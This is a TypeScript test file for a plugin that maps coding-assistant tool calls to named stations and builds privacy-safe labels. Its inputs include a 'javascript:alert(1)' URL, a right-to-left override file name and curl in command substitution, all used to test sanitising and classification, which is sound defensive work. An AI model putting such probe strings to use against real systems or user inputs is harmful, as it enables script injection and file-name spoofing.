import { expect, mock } from 'claude-code/testing'
import type { TestBody } from 'claude-code/testing'

import { test } from '../tests/kit'
import type { Board } from '../types'
import type { Entry } from '../types'
import { paintBraille, rowsOf, sumsFit } from './braille'
import { COLOR_NAMES, STATIONS, TRAIL_FADE_MS, TRAIL_HOLD_MS, classify, clean, describeNow, drawMap, firstLine, foldRows, formatMs, formatTokens, keepNewest, memoryIds, nowParts, routeOf, setupFrom, shortModel, stopOf, taskNotice, taskOf } from './map'
import { FOLDERS_KEPT, folderKey, keepModel, lastModelIn, markInOldKey, modelsOf } from './models'
import { idOf, newId } from './board'
import { afterClose, isOff, openUnlessOff, setOff } from './closed'
import type { Told } from './closed'
import { stepStatus } from './ended'
import { listRoom } from './pane'
import { hasGlyph } from './raster'
import { parseMap } from './scene'
import { stringsFor } from './text'

// The tests of cost print their figures. The types a mod is checked against have no console, so the tests name it.
declare const console: { log: (...args: unknown[]) => void }

const PANE = {
  plugin: 'lot-map',
  component: 'Pane',
  requestId: 'lot-map',
  props: { title: 'Map', isFocused: false, bodyColumns: 60, placement: 'dock', scroll: { offset: 0, bodyRows: 40 }, view: {} },
} as const

// Someone's own setup as it stands in settings: Russian labels and a memory of their own.
const OWN = {
  language: 'ru',
  coreName: 'ДОМ',
  memoryServers: ['recall'],
  memoryCommands: ['recall', 'check_recall'],
  memorySubcommands: ['add', 'memory'],
  memoryPaths: ['/.recall/'],
  memoryLabels: ['search=поиск', 'get_note=чтение записи'],
  hookRecords: true,
} as const
const SETUP = setupFrom(OWN)
const STRANGER = setupFrom({ language: 'en', coreName: 'CLAUDE', memoryServers: ['memory'], hookRecords: false })

test('every kind of call lands on its station', () => {
  const at = (tool: string, input: Record<string, unknown>) => classify(tool, input, SETUP).station
  expect(at('Bash', { command: 'recall memory journal --last 30' })).toBe('memory')
  expect(at('Bash', { command: 'python3 ~/.claude/scripts/recall-sync.py --apply' })).toBe('memory')
  expect(at('Bash', { command: 'python3 scripts/check_recall.py' })).toBe('memory')
  expect(at('Bash', { command: 'D=/tmp; cat $D/a | grep x; echo done' })).toBe('files')
  expect(at('Bash', { command: 'cat ~/.claude/projects/-Users-a/memory/x.md' })).toBe('memory')
  expect(at('Bash', { command: 'cat ~/.recall/x.md' })).toBe('memory')
  expect(at('Bash', { command: 'git push origin main' })).toBe('web')
  expect(at('Bash', { command: 'gh pr list' })).toBe('web')
  expect(at('Bash', { command: 'git status' })).toBe('shell')
  expect(at('Bash', { command: 'python3 _src/build.py' })).toBe('shell')
  expect(at('Read', { file_path: '/a/b/c/content.py' })).toBe('files')
  expect(at('Grep', { pattern: 'x' })).toBe('files')
  expect(at('Glob', { pattern: 'x' })).toBe('files')
  expect(at('Edit', { file_path: '/Users/a/.claude/projects/p/memory/n.md' })).toBe('memory')
  expect(at('mcp__recall__search', { query: 'x' })).toBe('memory')
  expect(at('mcp__Claude_Browser__navigate', { url: 'https://a.b/c' })).toBe('browser')
  expect(at('WebFetch', { url: 'https://a.b/c' })).toBe('web')
  expect(at('Agent', { description: 'x' })).toBe('agents')
  expect(at('Skill', { skill: 'pdf' })).toBe('skills')
  expect(at('AskUserQuestion', {})).toBe('you')
})

test('a command behind a wrapper is read as the command it runs', () => {
  const at = (command: string) => classify('Bash', { command }, STRANGER).station
  for (const command of [
    'sudo curl https://x.y',
    'sudo -u deploy curl https://x.y',
    'cat urls | xargs curl',
    'cat urls | xargs -n 1 -P 4 curl -s',
    'env A=1 curl x',
    'timeout 5 curl x',
    'timeout -s KILL 5 curl x',
    'time curl x',
    'nohup wget x',
    'sudo env A=1 nice -n 5 curl x',
    'git -C dir push',
    'git -c http.proxy=p --git-dir=.git fetch',
    'python -m pip install x',
    'python3.12 -m pip install x',
    'uv pip install x',
    'uv add x',
    'pipx install x',
    'poetry install',
    'npx -y create-foo',
    'pnpm dlx foo',
    'docker compose pull',
    'docker --context prod compose -f a.yml pull',
    'go get x',
    'go mod download',
    'apt-get install x',
    'sudo apt install x',
    'find . -exec curl {} \;',
    'find . -name "*.url" -exec sudo curl {} +',
  ]) expect(`${at(command)} ${command}`).toBe(`web ${command}`)

  for (const command of [
    'sudo cat /etc/hosts',
    'find . -name "*.tmp" -exec rm {} \;',
    'find . -type f | xargs grep x',
    'rm -rf build',
    'rmdir build',
    'env A=1 ls',
  ]) expect(`${at(command)} ${command}`).toBe(`files ${command}`)

  for (const command of [
    'find . -exec make {} \;',
    'sudo make install',
    'command -v curl',
    'git -C dir status',
    'python -m http.server',
    'docker compose up',
    'go build ./...',
    'xargs',
    'timeout 5',
  ]) expect(`${at(command)} ${command}`).toBe(`shell ${command}`)

  // The label is still the first word of the line, never one found further in.
  expect(classify('Bash', { command: 'sudo --preserve-env=HOME -u bob curl x' }, STRANGER).label).toBe('sudo')
  // A memory command behind a wrapper is the memory command.
  expect(classify('Bash', { command: 'timeout 30 recall memory journal' }, SETUP)).toEqual({ station: 'memory', label: 'memory' })
})

test('built-in tools land by what they are for, labelled by their name alone', () => {
  // Every input carries words of its own: none of them may reach the label.
  const content = { subject: 'private', description: 'private', prompt: 'private', plan: 'private', query: 'private', message: 'private', uri: 'private', server: 'private' }
  const seen = (tool: string) => {
    const { station, label } = classify(tool, content, STRANGER)
    return `${station} ${label}`
  }

  for (const tool of [
    'TaskCreate',
    'TaskUpdate',
    'TaskList',
    'TaskGet',
    'TodoWrite',
    'EnterPlanMode',
    'ExitPlanMode',
    'PushNotification',
    'ReportFindings',
    'SendUserMessage',
    'FetchInboxMessage',
    'SendFeedback',
    'ProposeGoal',
    'propose_skills',
    'WrapUp',
    'ShowOnboardingRolePicker',
    'OfferChromeSetup',
    'ReadWidgetContext',
    'EndConversation',
  ]) expect(seen(tool)).toBe(`you ${tool}`)

  for (const tool of [
    'CronCreate',
    'CronDelete',
    'CronList',
    'ScheduleWakeup',
    'RemoteTrigger',
    'ListAgents',
    'SubagentHandback',
    'SendFile',
    'Poll',
    'Yield',
    'ReadNotifications',
  ]) expect(seen(tool)).toBe(`agents ${tool}`)

  for (const tool of [
    'ListSkills',
    'SearchSkills',
    'SuggestSkills',
    'ListPlugins',
    'SearchPlugins',
    'SuggestPluginInstall',
    'ListConnectors',
    'SearchMcpRegistry',
    'SuggestConnectors',
    'WaitForMcpServers',
  ]) expect(seen(tool)).toBe(`skills ${tool}`)

  for (const tool of [
    'ArtifactComments',
    'ArtifactData',
    'SendToProject',
    'SendToProjectContext',
    'Projects',
    'ClaudeDesign',
    'DesignSync',
    'ShareOnboardingGuide',
    'PublishPlugin',
    'ListMcpResourcesTool',
    'ReadMcpResourceTool',
    'ReadMcpResourceDirTool',
  ]) expect(seen(tool)).toBe(`web ${tool}`)

  for (const tool of [
    'LSP',
  ]) expect(seen(tool)).toBe(`files ${tool}`)

  // They work with git, or run code: Shell, as before.
  for (const tool of [
    'EnterWorktree',
    'ExitWorktree',
    'REPL',
    'AppifactRepl',
  ]) expect(seen(tool)).toBe(`shell ${tool}`)
})

test("an MCP server's resources are memory when the server is a memory server, and never show the resource's address", () => {
  const seen = (tool: string, server: string, setup = STRANGER) => {
    const { station, label } = classify(tool, { server, uri: 'file:///Users/a/private.md' }, setup)
    return `${station} ${label}`
  }
  for (const tool of ['ListMcpResourcesTool', 'ReadMcpResourceTool', 'ReadMcpResourceDirTool']) {
    expect(seen(tool, 'memory')).toBe(`memory ${tool}`)
    expect(seen(tool, 'github')).toBe(`web ${tool}`)
    // A server named in the person's options counts as theirs.
    expect(seen(tool, 'recall', SETUP)).toBe(`memory ${tool}`)
  }
  // Listing every server's resources names none: the call is no memory call.
  expect(classify('ListMcpResourcesTool', {}, STRANGER).station).toBe('web')
})

test('an MCP name with doubled underscores reads with single spaces', () => {
  expect(classify('mcp__my__server__tool', {}, STRANGER).label).toBe('my: server tool')
})

test('the browser reached from a cloud session lands on Browser, with a label like the local one', () => {
  const seen = (tool: string, input: Record<string, unknown>) => classify(tool, input, STRANGER)
  expect(seen('mcp__remote-devices__Claude_Browser__navigate', { url: 'https://user:private@a.b/x?q=1' })).toEqual({ station: 'browser', label: 'a.b' })
  expect(seen('mcp__remote-devices__Claude_Browser__get_page_text', {})).toEqual({ station: 'browser', label: 'get page text' })
  expect(seen('mcp__remote-devices__Claude_Browser__computer', { action: 'type', text: 'private' })).toEqual({ station: 'browser', label: 'computer' })
  // Only the browser: the server's other tools stay where they were.
  expect(seen('mcp__remote-devices__computer_screenshot', {}).station).toBe('web')
})

test('out of the box, memory is only what every install has', () => {
  const at = (tool: string, input: Record<string, unknown>) => classify(tool, input, STRANGER).station
  expect(at('Read', { file_path: '/Users/a/.claude/projects/p/memory/n.md' })).toBe('memory')
  expect(at('Read', { file_path: '/Users/a/.recall/n.md' })).toBe('files')
  expect(at('mcp__memory__search_nodes', {})).toBe('memory')
  expect(at('mcp__recall__search', {})).toBe('web')
  expect(at('Bash', { command: 'recall memory journal' })).toBe('shell')
  expect(classify('mcp__memory__search_nodes', {}, STRANGER).label).toBe('search nodes')
})

test('serverStations puts a server on each station the person may name, and the row still reads server: tool', () => {
  const put = (station: string) => setupFrom({ serverStations: [`srv=${station}`] })
  for (const station of ['files', 'shell', 'web', 'browser', 'agents', 'skills', 'you']) {
    expect(classify('mcp__srv__list_things', { query: 'private' }, put(station))).toEqual({ station, label: 'srv: list things' })
  }
  // A string works as well as a list, and the other servers stay where they were.
  const two = setupFrom({ serverStations: 'srv=files, other = skills' })
  expect(classify('mcp__srv__read', {}, two).station).toBe('files')
  expect(classify('mcp__other__read', {}, two).station).toBe('skills')
  expect(classify('mcp__third__read', {}, two).station).toBe('web')
  // What the person sets wins over the mod's own route for a server it knows.
  expect(classify('mcp__Claude_Browser__navigate', { url: 'https://a.b/c' }, setupFrom({ serverStations: ['Claude_Browser=web'] }))).toEqual({ station: 'web', label: 'Claude_Browser: navigate' })
  // The server's resources follow it.
  expect(classify('ReadMcpResourceTool', { server: 'srv', uri: 'private://x' }, put('files'))).toEqual({ station: 'files', label: 'ReadMcpResourceTool' })
})

test('serverStations ignores an entry whose station is unknown, or is memory, the model or hooks', () => {
  const odd = setupFrom({ serverStations: ['a=nowhere', 'b=memory', 'c=model', 'd=hooks', 'e=', '=files', 'no-equals', 'f=files'] })
  expect([...odd.serverStations]).toEqual([['f', 'files']])
  expect(classify('mcp__a__x', {}, odd).station).toBe('web')
  expect(classify('mcp__b__x', {}, odd).station).toBe('web')
  expect(setupFrom({}).serverStations.size).toBe(0)
  expect(setupFrom({ serverStations: 7 }).serverStations.size).toBe(0)
})

test('commandStations puts a named command on the station the person chose, wherever the line runs it', () => {
  const setup = setupFrom({ commandStations: ['agent-dispatch=agents', 'gh = skills'] })
  const shell = (command: string, description = '') => classify('Bash', { command, description }, setup)
  expect(shell('agent-dispatch wait 20260101-000000-order --json')).toEqual({ station: 'agents', label: 'agent-dispatch' })
  // The row keeps the description Claude wrote for it, as any shell command does.
  expect(shell('agent-dispatch wait 20260101-000000-order', 'Wait for the order')).toEqual({ station: 'agents', label: 'Wait for the order' })
  // Wherever a command is found: behind another command, in a line handed to a shell, in a container, after `&&`.
  expect(shell('sudo agent-dispatch submit --order order.md').station).toBe('agents')
  expect(shell('env AGENT_DISPATCH_HOME=/tmp/home agent-dispatch status').station).toBe('agents')
  expect(shell('bash -c "cd /tmp && agent-dispatch accept 20260101-000000-order"').station).toBe('agents')
  expect(shell('docker exec box agent-dispatch status').station).toBe('agents')
  expect(shell('cd /tmp && timeout 60 agent-dispatch redo 20260101-000000-order').station).toBe('agents')
  // A name counts as it does in memoryCommands: the command, a script named for it, never a longer word.
  expect(shell('python3 bin/agent-dispatch-wait.py 20260101-000000-order').station).toBe('agents')
  expect(shell('agent-dispatcher run').station).toBe('shell')
  expect(shell('echo agent-dispatch').station).toBe('shell')
  // What the person sets wins over what the command's name says: gh reaches the network, and stays where it was put.
  expect(shell('gh pr list').station).toBe('skills')
  expect(classify('Bash', { command: 'gh pr list' }, setupFrom({})).station).toBe('web')
  // PowerShell is read the same way.
  expect(classify('PowerShell', { command: 'agent-dispatch.exe status' }, setup).station).toBe('agents')
})

test('a line that runs a placed command and another command that reaches the network goes to Network', () => {
  const setup = setupFrom({ commandStations: ['agent-dispatch=agents', 'gh=agents'] })
  const at = (command: string) => classify('Bash', { command }, setup).station
  expect(at('agent-dispatch status && curl https://example.com/x')).toBe('web')
  expect(at('agent-dispatch status; npm install left-pad')).toBe('web')
  // Also where the other command sits in brackets, which the search for the network reads on its own.
  expect(at('agent-dispatch submit --order "$(curl -s https://example.com/order.md)"')).toBe('web')
  // A placed command that reaches the network by its own name stays where it was put, alone or beside another placed one.
  expect(at('gh pr list')).toBe('agents')
  expect(at('agent-dispatch status && gh pr list')).toBe('agents')
  expect(at('echo "$(gh pr list)" && agent-dispatch status')).toBe('agents')
  // A line with nothing else that reaches the network stays as well.
  expect(at('agent-dispatch status && ls')).toBe('agents')
})

test('commandStations ignores an entry whose station is unknown, or is memory, the model or hooks', () => {
  const odd = setupFrom({ commandStations: ['a=nowhere', 'b=memory', 'c=model', 'd=hooks', 'e=', '=files', 'no-equals', 'f=files'] })
  expect([...odd.commandStations]).toEqual([['f', 'files']])
  expect(classify('Bash', { command: 'a run' }, odd).station).toBe('shell')
  expect(classify('Bash', { command: 'f run' }, odd).station).toBe('files')
  expect(setupFrom({}).commandStations.size).toBe(0)
  expect(setupFrom({ commandStations: 7 }).commandStations.size).toBe(0)
  // A string works as well as a list.
  expect([...setupFrom({ commandStations: 'one=agents, two = you' }).commandStations]).toEqual([['one', 'agents'], ['two', 'you']])
})

test('a command named in memoryCommands and in commandStations goes to Memory', () => {
  const both = setupFrom({ memoryCommands: ['recall'], commandStations: ['recall=files', 'deploy=agents'] })
  expect(classify('Bash', { command: 'recall search notes' }, both).station).toBe('memory')
  // Memory is asked first for the whole line, so it wins when the line runs both.
  expect(classify('Bash', { command: 'deploy now && recall add note' }, both).station).toBe('memory')
  expect(classify('Bash', { command: 'deploy now' }, both).station).toBe('agents')
})

test('a server named in memoryServers and in serverStations goes to Memory', () => {
  const both = setupFrom({ memoryServers: ['recall'], serverStations: ['recall=files'] })
  expect(classify('mcp__recall__search', {}, both)).toEqual({ station: 'memory', label: 'search' })
  expect(classify('ReadMcpResourceTool', { server: 'recall' }, both).station).toBe('memory')
})

test('labels never carry what was written or searched', () => {
  const label = (tool: string, input: Record<string, unknown>) => classify(tool, input, SETUP).label
  expect(label('Read', { file_path: '/a/b/c/content.py' })).toBe('c/content.py')
  expect(label('Bash', { command: 'recall add "private text" --category journal' })).toBe('add')
  expect(label('Bash', { command: 'recall memory journal --last 30' })).toBe('memory')
  expect(label('Bash', { command: 'recall add private words here' })).toBe('add')
  expect(label('Bash', { command: 'recall private words here' })).toBe('recall')
  expect(label('Bash', { command: 'recall "private text"' })).toBe('recall')
  expect(label('mcp__recall__search', { query: 'private' })).toBe('поиск')
  expect(label('mcp__recall__get_note', { id: 7 })).toBe('чтение записи #7')
  expect(label('WebFetch', { url: 'https://a.b/secret?x=1' })).toBe('a.b')
  expect(label('WebFetch', { url: 'https://user:private@a.b/x' })).toBe('a.b')
  expect(label('WebFetch', { url: 'a.b/reset?token=private' })).toBe('a.b')
  expect(label('WebFetch', { url: 'file:///Users/a/private.txt' })).toBe('file')
  expect(label('mcp__Claude_Browser__navigate', { url: 'https://user:private@a.b/x' })).toBe('a.b')
  expect(label('Grep', { pattern: 'private' })).toBe('Grep')
  expect(label('WebSearch', { query: 'private' })).toBe('поиск в сети')
})

test('a password never reaches a label, even with a slash, a question mark or a hash in it', () => {
  const label = (url: string) => classify('WebFetch', { url }, SETUP).label
  // The mark that cuts a password short may as well begin a path or a query with an `@` in it: neither reading is shown.
  expect(label('https://user:pa/ss@host.com/x')).toBe('https')
  expect(label('https://user:pa?ss@host.com')).toBe('https')
  expect(label('https://user:p#w@host.com')).toBe('https')
  expect(label('https://u:p%40ss@h.com')).toBe('h.com')
  expect(label('postgres://admin:hunter2@db.internal:5432/prod')).toBe('db.internal:5432')
  // A number after the colon may be a port or a password: neither reading is shown.
  expect(label('https://user:12345/x@host.com')).toBe('https')
  expect(label('https://host.com:8080/x?mail=a@b.com')).toBe('https')
  expect(label('https://host.com/x?mail=a@b.com')).toBe('host.com')
  expect(label('https://[::1]:8080/x')).toBe('[::1]:8080')
  expect(label('https://[::1]/x?tok=@secret')).toBe('[::1]')
  expect(label('https://[::1]/x?mail=a@b.com')).toBe('[::1]')
  expect(label('https://[::1]:8080/x?mail=a@b.com')).toBe('[::1]:8080')
  expect(label('https://[u:pa/ss@host.com/x')).toBe('https')
  expect(label('https://пример.рф/x')).toBe('пример.рф')
  expect(label('https://bad host/x')).toBe('https')
})

test('what follows an @ in a path, a query or an address with no host never reaches a label', () => {
  const label = (url: string) => classify('WebFetch', { url }, SETUP).label
  const inBrowser = (url: string) => classify('mcp__Claude_Browser__navigate', { url }, SETUP).label
  // An empty port, a word for a port, and a password with a mark in it before a second `@`.
  expect(label('https://example.com:/users/@private')).toBe('https')
  expect(label('https://example.com:x/users/@private')).toBe('https')
  expect(label('https://user:pa/ss@host.example/users/@private')).toBe('https')
  expect(label('https://user:p?a=1@host.example/?email=alice@private.internal')).toBe('https')
  expect(label('example.com:/users/@private')).toBe('')
  // No host in these at all: the scheme is the name.
  expect(label('mailto:alice@private.internal')).toBe('mailto')
  expect(label('data:text/plain;a@private')).toBe('data')
  expect(label('javascript:alert(1)//@private')).toBe('javascript')
  expect(inBrowser('mailto:alice@private.internal')).toBe('mailto')
  expect(inBrowser('about:blank')).toBe('about')
  // An unknown word before the colon may be a login: it is not shown, and neither is what follows.
  expect(label('alice:private@host.example/x')).toBe('')
  expect(label('thing:a@private')).toBe('')
  // A name with a dot and nothing else before the path is a host.
  expect(label('https://example.com/users/@private')).toBe('example.com')
  // With a login before it, the first `@` may as well stand in a password.
  expect(label('https://user:word@host.example/users/@private')).toBe('https')
  expect(label('localhost:3000/users/x')).toBe('localhost:3000')
  expect(label('example.com:8080')).toBe('example.com:8080')
  expect(label('https:/a.example/x')).toBe('a.example')
  expect(label('https:a.example/x')).toBe('a.example')
  expect(label('chrome://settings/x')).toBe('settings')
})

test('a name every object carries, like toString or constructor, is a name like any other: the call is seen and what it runs counts', () => {
  const NAMES = ['toString', 'constructor', 'hasOwnProperty', 'valueOf', 'isPrototypeOf', '__proto__']
  const at = (command: string) => classify('Bash', { command }, SETUP).station
  for (const name of NAMES) {
    // Not a command that runs another: the line is Shell's, not about files alone.
    expect(`${name}: ${at(`${name} ls`)}`).toBe(`${name}: shell`)
    // Not a command with subcommands either, however often it is repeated: the line is read, and the network command in it counts.
    expect(`${name}: ${at(`${Array(7).fill(name).join(' ')}; curl https://a.example`)}`).toBe(`${name}: web`)
    expect(`${name}: ${at(`${name} install x`)}`).toBe(`${name}: shell`)
    // No place of the palette goes by such a name.
    expect(`${name}: ${JSON.stringify(setupFrom({ colors: [`${name}=#ffffff`] }).colors)}`).toBe(`${name}: {}`)
  }
  // A drawing with such a tag is read to its end, and the tag is listed as one the painter does not know. A tag begins
  // with a letter, so `__proto__` is no tag at all.
  for (const name of NAMES.filter(one => /^[a-z]/i.test(one))) {
    expect(parseMap(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><${name} x="1"/><circle cx="5" cy="5" r="2"/></svg>`).unknown).toContain(`<${name}>`)
  }
  expect(Object.keys(COLOR_NAMES)).toContain('background')
})

test('a Windows path is read like any other: the last two parts, memory folders, command names', () => {
  const label = (tool: string, input: Record<string, unknown>) => classify(tool, input, SETUP).label
  const at = (tool: string, input: Record<string, unknown>, setup = SETUP) => classify(tool, input, setup).station
  expect(label('Read', { file_path: 'C:\\Users\\a\\private\\c\\content.py' })).toBe('c/content.py')
  expect(label('Edit', { file_path: 'C:\\Users\\a\\b/mixed\\n.md' })).toBe('mixed/n.md')
  expect(at('Read', { file_path: 'C:\\Users\\a\\.claude\\projects\\C--Users-a-p\\memory\\n.md' }, STRANGER)).toBe('memory')
  expect(at('Read', { file_path: 'C:\\Users\\a\\.recall\\n.md' })).toBe('memory')
  expect(at('Read', { file_path: 'C:\\Users\\a\\recall\\n.md' })).toBe('files')
  expect(at('Bash', { command: 'C:\\tools\\curl.exe -s https://a.b/list' })).toBe('web')
  expect(at('Bash', { command: 'C:\\Git\\cmd\\git.exe push origin main' })).toBe('web')
  expect(at('Bash', { command: 'C:\\tools\\grep.exe x C:\\Users\\a\\.recall\\n.md' })).toBe('memory')
  expect(label('Bash', { command: 'C:\\Users\\a\\private\\python.exe build.py' })).toBe('python')
  expect(label('Bash', { command: 'C:\\Users\\a\\private\\recall.exe add private words' })).toBe('add')
})

test('a memory command shows a word after it only when that word is a listed subcommand', () => {
  const label = (command: string) => classify('Bash', { command }, SETUP).label
  expect(label('recall add private words')).toBe('add')
  expect(label('recall hello world')).toBe('recall')
  expect(label('recall search private')).toBe('recall')
  expect(classify('mcp__recall__get_note', { id: 'note-7' }, SETUP).label).toBe('чтение записи #note-7')
  expect(classify('mcp__recall__get_note', { id: 'private words under id' }, SETUP).label).toBe('чтение записи')
})

test('a memory command is matched by its whole name, not by how any name starts', () => {
  const short = setupFrom({ memoryCommands: ['m', 'recall'] })
  const at = (command: string) => classify('Bash', { command }, short).station
  expect(at('mv a b')).toBe('files')
  expect(at('mkdir x')).toBe('files')
  expect(at('make all')).toBe('shell')
  expect(at('recallable --now')).toBe('shell')
  expect(at('m note')).toBe('memory')
  expect(at('recall-sync.py --apply')).toBe('memory')
  expect(at('python3 scripts/recall_check.py')).toBe('memory')
})

test('commands that reach the network light Network, also from inside another command', () => {
  const at = (command: string) => classify('Bash', { command }, SETUP).station
  expect(at('rsync -a a/ host:b/')).toBe('web')
  expect(at('nc -z host 80')).toBe('web')
  expect(at('npm install')).toBe('web')
  expect(at('npm test')).toBe('shell')
  expect(at('docker pull image')).toBe('web')
  expect(at('docker ps')).toBe('shell')
  expect(at('cat $(curl -s https://a.b/list)')).toBe('web')
  expect(at('cat `curl -s https://a.b/list`')).toBe('web')
  expect(at('cat "$(dirname x)/a"')).toBe('files')
})

test('a label loses what a terminal would act on', () => {
  expect(clean('a\u001b[31mred\u0007 b')).toBe('a [31mred b')
  expect(clean('line\nnext\ttab')).toBe('line next tab')
  expect(clean('x\u202egnp.exe')).toBe('x gnp.exe')
  // Characters that take no room, and the separators of lines and paragraphs.
  for (const hidden of ['؜', '​', '­', ' ', ' ', '⁠', '﻿', '‎']) expect(clean(`git${hidden}hub`)).toBe('git hub')
  // The joiners stay: an emoji of several parts and some scripts are written with them.
  expect(clean('family \u{1f468}‍\u{1f469}‍\u{1f467} here')).toBe('family \u{1f468}‍\u{1f469}‍\u{1f467} here')
  expect(clean('می‌خواهم')).toBe('می‌خواهم')
  // A cut never leaves half a character.
  expect(clean(`${'a'.repeat(118)}\u{1f600}\u{1f600}`)).toBe(`${'a'.repeat(118)}\u{1f600}\u{1f600}`)
  const cutShort = clean(`${'a'.repeat(118)}\u{1f600}\u{1f600}\u{1f600}`)
  expect(cutShort).toBe(`${'a'.repeat(118)}\u{1f600}…`)
  expect(/[\ud800-\udbff](?![\udc00-\udfff])/.test(cutShort)).toBe(false)
  expect([...clean('\u{1f600}'.repeat(200))].length).toBe(120)
  expect(firstLine(`${'\u{1f600}'.repeat(100)}\nmore`)).toBe(`${'\u{1f600}'.repeat(71)}…`)
  // The name of the core is cleaned and cut the same way.
  expect(setupFrom({ coreName: 'HO‮ME​' }).core).toBe('HO ME')
  expect(setupFrom({ coreName: '\u{1f600}'.repeat(20) }).core).toBe('\u{1f600}'.repeat(10))
  expect(clean('я'.repeat(200)).length).toBe(120)
})

test('a time never shows a part as large as the next unit: no `1000 ms`, `60.0 s` or `1 min 60 s`', () => {
  const t = stringsFor('en')
  expect(formatMs(999.6, t)).toBe('1.0 s')
  expect(formatMs(59_940, t)).toBe('59.9 s')
  expect(formatMs(59_960, t)).toBe('1 min 0 s')
  expect(formatMs(89_400, t)).toBe('1 min 29 s')
  expect(formatMs(119_500, t)).toBe('2 min 0 s')
  expect(formatMs(3_599_400, t)).toBe('59 min 59 s')
})

test('from an hour on a time reads in hours and whole minutes, in every language, and no part reaches the next unit', () => {
  const t = stringsFor('en')
  expect(formatMs(3_599_999, t)).toBe('1 h 0 min')
  expect(formatMs(3_600_000, t)).toBe('1 h 0 min')
  expect(formatMs(3_629_000, t)).toBe('1 h 0 min')
  expect(formatMs(3_630_000, t)).toBe('1 h 1 min')
  expect(formatMs(3_900_000, t)).toBe('1 h 5 min')
  expect(formatMs(7_199_000, t)).toBe('2 h 0 min')
  expect(formatMs(86_400_000, t)).toBe('24 h 0 min')
  expect(formatMs(3_900_000, stringsFor('ru'))).toBe('1 ч 5 мин')
  expect(formatMs(3_900_000, stringsFor('de'))).toBe('1 Std. 5 Min.')
  for (const language of ['en', 'ru', 'es', 'fr', 'de', 'it', 'pt', 'pt-BR'] as const) {
    // Every minute of two days: the minutes never read 60, and the unit before them is never `min` with seconds after.
    for (let minute = 60; minute <= 2880; minute++) {
      const written = formatMs(minute * 60_000 + 29_000, stringsFor(language))
      const [hours, minutes] = written.match(/\d+/g)!.map(Number)
      expect(hours).toBe(Math.floor(minute / 60))
      expect(minutes).toBe(minute % 60)
    }
  }
})

test('hook helpers', () => {
  expect(memoryIds('• [#1971 excerpt] and [now #45] and [todo #3] and [#1971 again]')).toEqual(['1971', '45', '3'])
  expect(firstLine('\nBlocked by x: rule.\nCommand: secret')).toBe('Blocked by x: rule.')
  expect(formatMs(1500, stringsFor('en'))).toBe('1.5 s')
  expect(formatMs(1500, stringsFor('ru'))).toBe('1.5 с')
  expect(formatMs(1500, stringsFor('de'))).toBe('1,5 s')
  expect(stringsFor('en').records(1, '#7')).toBe('1 record: #7')
  expect(stringsFor('en').stations.web).toBe('Network')
})

const LANGUAGES = ['en', 'ru', 'es', 'fr', 'de', 'it', 'pt', 'pt-BR', 'vi'] as const

test('every language has every word, in a table of its own', () => {
  const en = stringsFor('en')
  for (const language of LANGUAGES) {
    const t = stringsFor(language)
    expect(Object.keys(t).sort()).toEqual(Object.keys(en).sort())
    expect(Object.keys(t.stations).sort()).toEqual(Object.keys(en.stations).sort())
    expect(Object.values(t.stations).every(name => name !== '')).toBe(true)
  }
  expect(new Set(LANGUAGES.map(language => stringsFor(language).title)).size).toBe(LANGUAGES.length)
  expect(stringsFor('constructor').title).toBe(en.title)
})

test('the terminal picture\'s font has every letter the map writes, in every language', () => {
  const words = LANGUAGES.flatMap(language => Object.values(stringsFor(language).stations))
  const missing = [...new Set([...words.join(''), ...'0123456789%×↓→·…◆+ abcdefghijklmnopqrstuvwxyz.CLAUDEM'])].filter(ch => !hasGlyph(ch))
  expect(missing).toEqual([])
})

test('the braille map has room for every station\'s name, whole and beside all it can carry, in every language', () => {
  // The most a name carries: a count, and the mark of what went wrong.
  const board: Board = { entries: [], counts: Object.fromEntries(STATIONS.map(s => [s.id, 888])), faults: Object.fromEntries(STATIONS.map(s => [s.id, 100])) }
  for (const language of LANGUAGES) {
    for (const layout of ['you-top', 'you-bottom'] as const) {
      const setup = setupFrom({ language, layout })
      // At its smallest and at its largest.
      for (const [columns, rows] of [[50, 17], [76, 21]] as const) {
        const grid = rowsOf(paintBraille(board, 1_000_000, setup, columns, rows)).join('\n')
        for (const name of Object.values(setup.t.stations)) expect(grid).toContain(`${name} 888 !99+`)
        // Every letter of the language is one a cell holds: none became a question mark.
        expect(grid).not.toContain('?')
        // With `contextCost` the sums are drawn for all the stations or for none: either way no name is cut.
        const costly = setupFrom({ language, layout, contextCost: true })
        const spent = Object.fromEntries(STATIONS.map(s => [s.id, 456_000]))
        const summed = rowsOf(paintBraille({ entries: [], counts: board.counts, spent }, 1_000_000, costly, columns, rows)).join('\n')
        const isRoom = sumsFit(costly, columns, rows, board.counts)
        for (const name of Object.values(costly.t.stations)) expect(summed).toContain(isRoom ? `${name} 888 +456k` : `${name} 888`)
        expect(summed.includes('456k')).toBe(isRoom)
      }
    }
  }
})

for (const [language, row] of [['es', 'Archivos  b/content.py'], ['fr', 'Fichiers   b/content.py'], ['de', 'Dateien    b/content.py'], ['it', 'File      b/content.py'], ['pt', 'Ficheiros b/content.py'], ['pt-BR', 'Arquivos  b/content.py'], ['vi', 'File     b/content.py']] as const) {
  test(`the pane speaks ${language}, its columns even`, { options: { language } }, async ($, on) => {
    on('clock.now', () => ({ value: 1_000_000 }))
    on('tool.call', () => ({ result: {} }))
    await $.tool.call({ tool: 'Read', file_path: '/a/b/content.py' })

    const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
    expect((await ui.find({ type: 'Text', text: /b\/content\.py/ }))?.text).toContain(row)
    await ui.unmount()
  })
}

test('paneBackground is the theme\'s unless it is transparent or a colour', () => {
  expect(setupFrom({}).paneBackground).toBe('theme')
  expect(setupFrom({ paneBackground: 'transparent' }).paneBackground).toBe('transparent')
  expect(setupFrom({ paneBackground: ' Transparent ' }).paneBackground).toBe('transparent')
  expect(setupFrom({ paneBackground: '#0A0F1A' }).paneBackground).toBe('#0a0f1a')
  expect(setupFrom({ paneBackground: '#abc' }).paneBackground).toBe('#aabbcc')
  for (const odd of ['clear', 'red', '#12345', 'rgb(1,2,3)', '', 7, true]) expect(setupFrom({ paneBackground: odd }).paneBackground).toBe('theme')
})

test('options that make no sense count as not set', () => {
  const odd = setupFrom({ language: 'xx', coreName: '   ', memoryServers: 7, memoryLabels: ['no-equals', '=x', 'y='], hookRecords: 'yes' })
  expect(odd.t.idle).toBe(stringsFor('en').idle)
  expect(odd.core).toBe('CLAUDE')
  expect(odd.memoryServers.size).toBe(0)
  expect(odd.memoryLabels.size).toBe(0)
  expect(odd.hookRecords).toBe(false)
})

